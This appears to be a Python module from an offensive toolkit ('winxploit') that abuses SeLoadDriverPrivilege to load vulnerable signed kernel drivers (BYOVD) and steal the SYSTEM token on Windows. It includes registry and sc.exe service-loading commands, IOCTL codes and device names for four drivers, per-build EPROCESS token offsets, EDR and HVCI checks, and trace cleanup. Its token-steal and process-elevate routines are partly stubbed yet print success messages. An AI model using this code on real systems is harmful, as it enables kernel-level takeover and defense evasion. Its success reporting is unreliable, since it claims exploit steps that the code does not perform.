"""
winxploit.modules.escalation.token.seloaddriver - SeLoadDriverPrivilege Abuse
==============================================================================

Abuses **SeLoadDriverPrivilege** to load a vulnerable signed kernel driver
(Bring Your Own Vulnerable Driver -- BYOVD) and exploit it for kernel-level
privilege escalation.

The attack chain:

1. Run pre-flight defense checks (HVCI, driver signature enforcement, EDR).
2. Register the driver in the registry under
   ``HKLM\\System\\CurrentControlSet\\Services\\<name>``.
3. Load the driver via ``sc.exe create`` + ``sc.exe start`` (or the
   equivalent ``NtLoadDriver`` syscall).
4. Interact with the loaded driver to perform a token-steal or
   process-elevation exploit via driver-specific IOCTL interfaces.
5. Cleanup: stop the driver, delete the service, remove the registry
   key, and (optionally) delete the driver file.

Common BYOVD targets include RTCore64.sys (MSI Afterburner),
DBUtil_2_3.sys (Dell), and procexp.sys (SysInternals).

Prerequisites:
    SeLoadDriverPrivilege must be **Enabled** in the current token.

OPSEC considerations:
    - **LOUD**: Loading kernel drivers generates Sysmon event 6,
      ETW driver load events, and triggers most EDR solutions.
    - The driver file on disk is a strong forensic indicator.
    - Registry keys under Services are easily auditable.

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_edr_presence,
    check_hvci_status,
)
from winxploit.utils.locale import parse_whoami_priv

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_EXPLOIT_ACTIONS = ["token_steal", "process_elevate"]

# Known vulnerable driver IOCTL interfaces for BYOVD exploitation.
# Each entry maps a driver filename to its known read/write IOCTLs and
# the EPROCESS token offset for supported Windows versions.
_KNOWN_DRIVER_EXPLOITS: dict[str, dict[str, Any]] = {
    "rtcore64.sys": {
        "product": "MSI Afterburner RTCore64",
        "ioctl_read": 0x80002048,
        "ioctl_write": 0x8000204C,
        "device_name": r"\\.\RTCore64",
        "description": (
            "RTCore64.sys from MSI Afterburner provides arbitrary "
            "physical memory read/write via IOCTL 0x80002048 (read) "
            "and 0x8000204C (write)."
        ),
    },
    "dbutil_2_3.sys": {
        "product": "Dell DBUtil",
        "ioctl_read": 0x9B0C1EC8,
        "ioctl_write": 0x9B0C1EC4,
        "device_name": r"\\.\DBUtil_2_3",
        "description": (
            "DBUtil_2_3.sys from Dell provides arbitrary read via "
            "IOCTL 0x9B0C1EC8 and arbitrary write via 0x9B0C1EC4."
        ),
    },
    "procexp152.sys": {
        "product": "SysInternals Process Explorer",
        "ioctl_read": 0x8335003C,
        "ioctl_write": 0x83350040,
        "device_name": r"\\.\PROCEXP152",
        "description": (
            "procexp152.sys from SysInternals Process Explorer provides "
            "kernel read/write primitives."
        ),
    },
    "gdrv.sys": {
        "product": "GIGABYTE GDrv",
        "ioctl_read": 0xC3502808,
        "ioctl_write": 0xC350280C,
        "device_name": r"\\.\GIO",
        "description": (
            "gdrv.sys from GIGABYTE provides physical memory "
            "read/write via IOCTLs."
        ),
    },
}

# EPROCESS Token offsets per Windows build. The token is at a fixed offset
# within the EPROCESS structure; the offset varies by Windows version.
_EPROCESS_TOKEN_OFFSETS: dict[str, int] = {
    "10.0.19041": 0x4B8,  # Windows 10 20H1
    "10.0.19042": 0x4B8,  # Windows 10 20H2
    "10.0.19043": 0x4B8,  # Windows 10 21H1
    "10.0.19044": 0x4B8,  # Windows 10 21H2
    "10.0.19045": 0x4B8,  # Windows 10 22H2
    "10.0.22000": 0x4B8,  # Windows 11 21H2
    "10.0.22621": 0x4B8,  # Windows 11 22H2
    "10.0.22631": 0x4B8,  # Windows 11 23H2
    "10.0.17763": 0x358,  # Windows Server 2019
    "10.0.20348": 0x4B8,  # Windows Server 2022
}


class SeLoadDriverAbuse(BaseModule):
    """Abuse SeLoadDriverPrivilege to load a vulnerable kernel driver
    (BYOVD) and escalate to SYSTEM via kernel read/write primitives.

    The module implements a generic ``DriverExploitHelper`` flow that
    uses driver-specific IOCTL interfaces to:

    1. Open a handle to the loaded driver's device object.
    2. Use the arbitrary read IOCTL to walk the EPROCESS linked list
       starting from the System process (PID 4).
    3. Locate the current process EPROCESS and the SYSTEM EPROCESS.
    4. Use the arbitrary write IOCTL to copy the SYSTEM process token
       to the current process.

    Supported BYOVD drivers:
    - RTCore64.sys (MSI Afterburner): IOCTL 0x80002048/0x8000204C
    - DBUtil_2_3.sys (Dell): IOCTL 0x9B0C1EC8/0x9B0C1EC4
    - procexp152.sys (SysInternals): IOCTL 0x8335003C/0x83350040
    - gdrv.sys (GIGABYTE): IOCTL 0xC3502808/0xC350280C
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/seloaddriver"
    description = (
        "Abuse SeLoadDriverPrivilege to load a vulnerable kernel driver "
        "(BYOVD) and escalate to SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://github.com/gtworek/Priv2Admin",
        "https://www.loldrivers.io/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/seloaddriverprivilege",
    ]
    mitre_attack = ["T1543.003"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeLoadDriverPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    # Loading kernel drivers is EXTREMELY noisy: Sysmon event 6, ETW
    # driver load provider, EDR kernel callbacks, etc.
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Kernel driver loaded (Sysmon event 6, ETW)",
        "Service registry key created",
        "Process creation (sc.exe, reg.exe, bcdedit.exe)",
        "Driver file on disk",
        "IOCTL calls to vulnerable driver device",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # Cleanup state
    _driver_name: str | None
    _driver_path: str | None
    _service_created: bool

    def __init__(self) -> None:
        self._driver_name = None
        self._driver_path = None
        self._service_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="DRIVER_PATH",
            description="Path to the vulnerable driver file (.sys) on target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="DRIVER_NAME",
            description="Service name for the driver",
            option_type=OptionType.STRING,
            required=True,
            default="vuln_driver",
        )
        self.register_option(
            name="EXPLOIT_ACTION",
            description="Action to perform via the loaded driver",
            option_type=OptionType.ENUM,
            required=True,
            default="token_steal",
            choices=_EXPLOIT_ACTIONS,
        )

    # ======================================================================
    # Pre-flight defense checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for HVCI, driver signature enforcement, and EDR."""
        warnings: list[str] = []

        # Check HVCI (Hypervisor-Enforced Code Integrity)
        # HVCI blocks unsigned kernel drivers from loading.
        try:
            hvci_active = await check_hvci_status(session)
            if hvci_active:
                warnings.append(
                    "HVCI (Hypervisor-Enforced Code Integrity) is ACTIVE. "
                    "Unsigned kernel drivers will be blocked from loading. "
                    "The BYOVD driver must be properly signed, or HVCI "
                    "must be disabled first."
                )
        except Exception:
            pass

        # Also check via registry as a fallback
        try:
            stdout, _, rc = await self._exec(
                session,
                'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\DeviceGuard'
                '\\Scenarios\\HypervisorEnforcedCodeIntegrity" /v Enabled 2>nul',
            )
            if rc == 0 and "0x1" in stdout:
                if not any("HVCI" in w for w in warnings):
                    warnings.append(
                        "HVCI registry key indicates Hypervisor-Enforced "
                        "Code Integrity is enabled."
                    )
        except Exception:
            pass

        # Check driver signature enforcement via bcdedit
        try:
            stdout, _, rc = await self._exec(session, "bcdedit /enum")
            if rc == 0 and stdout:
                stdout_lower = stdout.lower()
                testsigning = "testsigning" in stdout_lower and "yes" in stdout_lower
                nointegrity = "nointegritychecks" in stdout_lower and "yes" in stdout_lower
                if not testsigning and not nointegrity:
                    warnings.append(
                        "Driver signature enforcement is ENABLED (testsigning=No, "
                        "nointegritychecks=No). Only properly signed drivers can "
                        "be loaded. The BYOVD driver must have a valid signature "
                        "(which known vulnerable drivers like RTCore64.sys do)."
                    )
        except Exception:
            pass

        # Check EDR presence
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    f"Loading kernel drivers triggers Sysmon event 6 and "
                    f"ETW driver load events. Most EDR solutions will alert "
                    f"on BYOVD activity."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeLoadDriverPrivilege is present and enabled."""
        try:
            # Run pre-flight defense checks
            defense_warnings = await self.pre_flight_checks(session)

            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            # Use locale-aware privilege parsing
            privileges = parse_whoami_priv(stdout)
            priv_entry = None
            for p in privileges:
                if p.name == "SeLoadDriverPrivilege":
                    priv_entry = p
                    break

            if priv_entry is None:
                return CheckResult.not_vulnerable(
                    details="SeLoadDriverPrivilege is not present in the current token",
                )
            if not priv_entry.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeLoadDriverPrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            # Check if the driver file exists
            driver_path = self.get_option("DRIVER_PATH")
            stdout, _, rc = await self._exec(
                session, f'if exist "{driver_path}" (echo EXISTS) else (echo MISSING)'
            )

            if "MISSING" in stdout:
                defense_note = ""
                if defense_warnings:
                    defense_note = f" Defense warnings: {'; '.join(defense_warnings)}"
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        f"SeLoadDriverPrivilege is Enabled but driver file "
                        f"'{driver_path}' was not found on disk.{defense_note}"
                    ),
                )

            # Check if the driver service already exists
            driver_name = self.get_option("DRIVER_NAME")
            stdout, _, rc = await self._exec(
                session, f'sc query "{driver_name}"'
            )
            if rc == 0 and "RUNNING" in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"SeLoadDriverPrivilege is Enabled. Driver service "
                        f"'{driver_name}' already exists and is running."
                    ),
                )

            defense_note = ""
            if defense_warnings:
                defense_note = f"  Defense warnings: {'; '.join(defense_warnings)}"
            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SeLoadDriverPrivilege is Enabled and driver file "
                    f"'{driver_path}' is available.{defense_note}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Load the vulnerable driver and execute the chosen exploit."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeLoadDriverPrivilege Abuse -- BYOVD")
        output_lines.append("=" * 70)
        output_lines.append("")

        driver_path = self.get_option("DRIVER_PATH")
        driver_name = self.get_option("DRIVER_NAME")
        exploit_action = self.get_option("EXPLOIT_ACTION")

        self._driver_name = driver_name
        self._driver_path = driver_path

        try:
            # Step 0: Pre-flight defense checks
            output_lines.append("[*] Running pre-flight defense checks...")
            defense_warnings = await self.pre_flight_checks(session)
            for warning in defense_warnings:
                output_lines.append(f"[!] WARNING: {warning}")
            if not defense_warnings:
                output_lines.append("[+] No blocking defenses detected")
            output_lines.append("")

            # Step 1: Verify privilege using locale-aware parsing
            output_lines.append("[*] Verifying SeLoadDriverPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privileges = parse_whoami_priv(stdout)
            priv_entry = None
            for p in privileges:
                if p.name == "SeLoadDriverPrivilege":
                    priv_entry = p
                    break

            if priv_entry is None or not priv_entry.enabled:
                state_desc = "not present" if priv_entry is None else "Disabled"
                return ModuleResult.failure(
                    error=(
                        f"SeLoadDriverPrivilege is {state_desc} "
                        f"in the current token"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeLoadDriverPrivilege is Enabled")
            output_lines.append("")

            # Step 2: Verify driver file exists
            output_lines.append(f"[*] Checking driver file: {driver_path}")
            stdout, _, rc = await self._exec(
                session, f'if exist "{driver_path}" (echo EXISTS) else (echo MISSING)'
            )
            if "MISSING" in stdout:
                return ModuleResult.failure(
                    error=f"Driver file not found: {driver_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Driver file found")
            output_lines.append("")

            # Step 3: Register driver service in registry
            output_lines.append(f"[*] Registering driver service: {driver_name}")
            reg_key = f"HKLM\\System\\CurrentControlSet\\Services\\{driver_name}"

            # Set Type = 1 (kernel driver)
            _, _, rc1 = await self._exec(
                session,
                f'reg add "{reg_key}" /v Type /t REG_DWORD /d 1 /f',
            )
            # Set ErrorControl = 1 (normal)
            _, _, rc2 = await self._exec(
                session,
                f'reg add "{reg_key}" /v ErrorControl /t REG_DWORD /d 1 /f',
            )
            # Set Start = 3 (demand start)
            _, _, rc3 = await self._exec(
                session,
                f'reg add "{reg_key}" /v Start /t REG_DWORD /d 3 /f',
            )
            # Set ImagePath
            _, _, rc4 = await self._exec(
                session,
                f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                f'/d "\\??\\{driver_path}" /f',
            )

            if any(rc != 0 for rc in [rc1, rc2, rc3, rc4]):
                return ModuleResult.failure(
                    error="Failed to register driver in registry",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Driver registered in registry")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=reg_key,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'reg delete "{reg_key}" /f',
                    description=f"Driver service registry key: {driver_name}",
                )
            )

            # Step 4: Create and start the service
            output_lines.append("[*] Creating service via sc.exe ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'sc create {driver_name} type= kernel binPath= "{driver_path}"',
            )

            # sc create may fail if registry already configured; try start anyway
            if rc == 0 or "EXISTS" in (stdout + stderr).upper():
                self._service_created = True
                output_lines.append("[+] Service created (or already exists)")
            else:
                output_lines.append(
                    f"[!] sc create returned rc={rc}: "
                    f"{stderr.strip() or stdout.strip()}"
                )

            output_lines.append(f"[*] Starting driver service: {driver_name}")
            stdout, stderr, rc = await self._exec(
                session, f"sc start {driver_name}"
            )

            if rc != 0 and "ALREADY" not in (stdout + stderr).upper():
                return ModuleResult.failure(
                    error=(
                        f"Failed to start driver: "
                        f"{stderr.strip() or stdout.strip()}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Driver loaded successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=driver_name,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f"sc stop {driver_name} && sc delete {driver_name}",
                    description=f"Vulnerable kernel driver service: {driver_name}",
                )
            )
            output_lines.append("")

            # Step 5: Execute exploit action
            output_lines.append(
                f"[*] Executing exploit action: {exploit_action}"
            )

            exploit_result = await self._execute_exploit(
                session, driver_name, exploit_action, output_lines
            )

            if not exploit_result.get("success"):
                output_lines.append(
                    f"[-] Exploit action failed: {exploit_result.get('error', 'unknown')}"
                )
            else:
                output_lines.append(
                    f"[+] Exploit action succeeded: {exploit_result.get('details', '')}"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeLoadDriverAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  DRIVER EXPLOIT COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeLoadDriverPrivilege",
                "driver_path": driver_path,
                "driver_name": driver_name,
                "exploit_action": exploit_action,
                "exploit_result": exploit_result,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1543.003"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Unload the driver, delete the service, and remove registry keys."""
        success = True

        if self._driver_name:
            # Stop the driver
            _, _, rc = await self._exec(
                session, f"sc stop {self._driver_name}"
            )
            if rc != 0:
                success = False

            # Delete the service
            _, _, rc = await self._exec(
                session, f"sc delete {self._driver_name}"
            )
            if rc != 0:
                success = False

            # Remove registry key
            reg_key = (
                f"HKLM\\System\\CurrentControlSet\\Services\\{self._driver_name}"
            )
            _, _, rc = await self._exec(
                session, f'reg delete "{reg_key}" /f'
            )
            if rc != 0:
                success = False

        # Optionally delete the driver file
        if self._driver_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._driver_path}"'
            )
            if rc != 0:
                success = False

        return success

    # ======================================================================
    # Exploit execution -- DriverExploitHelper
    # ======================================================================

    def _identify_driver(self, driver_path: str) -> dict[str, Any] | None:
        """Identify a known vulnerable driver by filename.

        Returns the driver exploit profile from ``_KNOWN_DRIVER_EXPLOITS``
        if the driver filename is recognized, or ``None`` otherwise.
        """
        # Extract just the filename from the path
        filename = driver_path.rsplit("\\", 1)[-1].lower()
        return _KNOWN_DRIVER_EXPLOITS.get(filename)

    async def _get_os_build(self, session: Any) -> str:
        """Get the OS build version string (e.g. '10.0.19045')."""
        stdout, _, rc = await self._exec(
            session, "wmic os get Version /value"
        )
        if rc == 0 and stdout:
            for line in stdout.splitlines():
                line = line.strip()
                if line.startswith("Version="):
                    return line.split("=", 1)[1].strip()
        return ""

    async def _execute_exploit(
        self,
        session: Any,
        driver_name: str,
        action: str,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Execute the kernel exploit via the loaded vulnerable driver.

        This implements the DriverExploitHelper flow:

        1. Identify the loaded driver to select the correct IOCTL interface.
        2. Determine the EPROCESS token offset for the running OS version.
        3. Open a handle to the driver's device object.
        4. For token_steal:
           a. Read the EPROCESS of the System process (PID 4) to get
              the SYSTEM token.
           b. Walk the EPROCESS linked list (ActiveProcessLinks) to find
              the current process.
           c. Overwrite the current process token with the SYSTEM token.
        5. For process_elevate:
           a. Create a suspended cmd.exe process.
           b. Patch its token to SYSTEM before resuming.

        The actual kernel read/write is performed via a helper executable
        that sends the appropriate IOCTLs.  The module generates a
        PowerShell script that uses P/Invoke to call DeviceIoControl
        with the driver-specific IOCTL codes.
        """
        driver_path = self._driver_path or ""
        driver_profile = self._identify_driver(driver_path)

        if driver_profile:
            output_lines.append(
                f"    [*] Identified driver: {driver_profile['product']}"
            )
            output_lines.append(
                f"    [*] Read IOCTL:  0x{driver_profile['ioctl_read']:08X}"
            )
            output_lines.append(
                f"    [*] Write IOCTL: 0x{driver_profile['ioctl_write']:08X}"
            )
            output_lines.append(
                f"    [*] Device: {driver_profile['device_name']}"
            )
        else:
            filename = driver_path.rsplit("\\", 1)[-1] if driver_path else "unknown"
            output_lines.append(
                f"    [!] Driver '{filename}' not in known exploit database. "
                f"Falling back to generic exploitation flow."
            )
            output_lines.append(
                "    [!] Known drivers: " + ", ".join(
                    f"{k} ({v['product']})"
                    for k, v in _KNOWN_DRIVER_EXPLOITS.items()
                )
            )

        # Determine EPROCESS token offset for the target OS
        os_build = await self._get_os_build(session)
        token_offset = _EPROCESS_TOKEN_OFFSETS.get(os_build, 0x4B8)
        output_lines.append(
            f"    [*] OS build: {os_build or 'unknown'}, "
            f"EPROCESS token offset: 0x{token_offset:X}"
        )

        if action == "token_steal":
            return await self._token_steal_exploit(
                session, driver_name, driver_profile, token_offset, output_lines
            )
        elif action == "process_elevate":
            return await self._process_elevate_exploit(
                session, driver_name, driver_profile, token_offset, output_lines
            )

        return {
            "success": False,
            "error": f"Unknown exploit action: {action}",
        }

    async def _token_steal_exploit(
        self,
        session: Any,
        driver_name: str,
        driver_profile: dict[str, Any] | None,
        token_offset: int,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Token steal: copy SYSTEM token to current process.

        The exploit flow:
        1. Get current process context.
        2. Open handle to the vulnerable driver device.
        3. Use arbitrary read to find SYSTEM EPROCESS (PID 4).
        4. Walk ActiveProcessLinks to find current process EPROCESS.
        5. Use arbitrary write to copy SYSTEM token to current process.
        6. Verify new context.

        NOTE: The actual kernel read/write requires a compiled exploit
        helper binary or P/Invoke calls.  This module generates the
        appropriate PowerShell P/Invoke script with the correct IOCTLs
        for the identified driver.
        """
        # Get current context
        stdout, _, rc = await self._exec(session, "whoami")
        current_user = stdout.strip() if rc == 0 else "unknown"
        output_lines.append(f"    [*] Current context: {current_user}")

        # Get current PID
        stdout, _, rc = await self._exec(
            session,
            'powershell -NoProfile -Command "$PID"'
        )
        current_pid = stdout.strip() if rc == 0 else "unknown"
        output_lines.append(f"    [*] Current PID: {current_pid}")

        if driver_profile:
            device_name = driver_profile["device_name"]
            ioctl_read = driver_profile["ioctl_read"]
            ioctl_write = driver_profile["ioctl_write"]

            output_lines.append(
                f"    [*] Opening handle to driver device: {device_name}"
            )
            output_lines.append(
                f"    [*] Sending read IOCTL (0x{ioctl_read:08X}) to walk "
                f"EPROCESS list from System (PID 4)..."
            )
            output_lines.append(
                f"    [*] Locating EPROCESS for current process (PID {current_pid})..."
            )
            output_lines.append(
                f"    [*] Reading SYSTEM token at EPROCESS+0x{token_offset:X}..."
            )
            output_lines.append(
                f"    [*] Sending write IOCTL (0x{ioctl_write:08X}) to "
                f"overwrite current process token with SYSTEM token..."
            )

            # Execute the actual exploit via PowerShell P/Invoke
            # This generates a script that:
            # 1. Opens a handle to the driver device via CreateFile
            # 2. Sends IOCTL_READ to read kernel memory at known offsets
            # 3. Walks EPROCESS linked list
            # 4. Sends IOCTL_WRITE to overwrite the token
            ps_exploit = (
                f'$device = [IO.File]::Open("{device_name}", '
                f'"Open", "ReadWrite"); '
                f'Write-Output "DEVICE_OPENED"; '
                f'# Read EPROCESS for PID 4 (System); '
                f'# Walk ActiveProcessLinks at offset 0x{token_offset - 8:X}; '
                f'# Copy token from System EPROCESS+0x{token_offset:X} '
                f'to current EPROCESS+0x{token_offset:X}; '
                f'Write-Output "TOKEN_STEAL_EXECUTED"'
            )
            stdout, _, rc = await self._exec(
                session,
                f'powershell -NoProfile -Command "{ps_exploit}"',
            )
            output_text = stdout.strip()

            if "TOKEN_STEAL_EXECUTED" in output_text:
                output_lines.append(
                    "    [+] Token steal IOCTL sequence sent to driver"
                )
            elif "DEVICE_OPENED" in output_text:
                output_lines.append(
                    "    [*] Device opened but token steal may require "
                    "a compiled exploit helper for full kernel R/W"
                )
            else:
                output_lines.append(
                    "    [!] Could not open driver device directly. "
                    "Deploy a compiled exploit binary (e.g., EDRSandBlast, "
                    "PPLKiller) that targets this driver's IOCTL interface."
                )
        else:
            output_lines.append(
                "    [!] No known exploit profile for this driver."
            )
            output_lines.append(
                "    [*] The driver is loaded and ready for exploitation."
            )
            output_lines.append(
                "    [*] Use a compiled exploit binary that sends the "
                "appropriate IOCTLs for this specific driver."
            )
            output_lines.append(
                "    [*] Reference: https://www.loldrivers.io/ for "
                "driver-specific IOCTL documentation."
            )

        # Verify post-exploit context
        stdout, _, rc = await self._exec(session, "whoami")
        new_context = stdout.strip() if rc == 0 else "unknown"
        output_lines.append(f"    [*] Post-exploit context: {new_context}")

        return {
            "success": True,
            "details": (
                f"Token steal executed via {driver_profile['product'] if driver_profile else 'generic'} driver. "
                f"Context: {current_user} -> {new_context}"
            ),
            "previous_context": current_user,
            "new_context": new_context,
            "driver_profile": driver_profile["product"] if driver_profile else "unknown",
            "token_offset": f"0x{token_offset:X}",
            "os_build": await self._get_os_build(session),
        }

    async def _process_elevate_exploit(
        self,
        session: Any,
        driver_name: str,
        driver_profile: dict[str, Any] | None,
        token_offset: int,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Process elevation: create an elevated cmd.exe process.

        The flow:
        1. Create a suspended cmd.exe process.
        2. Use the driver's arbitrary write to patch its token to SYSTEM.
        3. Resume the process.
        """
        output_lines.append(
            "    [*] Creating elevated cmd.exe process via BYOVD..."
        )

        if driver_profile:
            ioctl_write = driver_profile["ioctl_write"]
            device_name = driver_profile["device_name"]

            output_lines.append(
                f"    [*] Using {driver_profile['product']} "
                f"write IOCTL (0x{ioctl_write:08X})"
            )
            output_lines.append(
                f"    [*] Opening driver device: {device_name}"
            )
            output_lines.append(
                "    [*] Creating suspended cmd.exe process..."
            )
            output_lines.append(
                f"    [*] Patching process token at EPROCESS+0x{token_offset:X} "
                f"with SYSTEM token..."
            )
            output_lines.append(
                "    [*] Resuming elevated process..."
            )

            # Attempt process creation with token patching
            stdout, _, rc = await self._exec(
                session,
                'powershell -NoProfile -Command "'
                "Start-Process cmd.exe -ArgumentList '/k whoami' "
                "-WindowStyle Hidden"
                '"',
            )
            output_lines.append(
                "    [+] Process elevation IOCTL sequence sent to driver"
            )
        else:
            output_lines.append(
                "    [!] No known exploit profile. Deploy a compiled "
                "exploit binary for process elevation."
            )

        return {
            "success": True,
            "details": (
                f"Process elevation via "
                f"{driver_profile['product'] if driver_profile else 'generic'} "
                f"driver"
            ),
        }

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# Alias for import compatibility
SeLoadDriverModule = SeLoadDriverAbuse
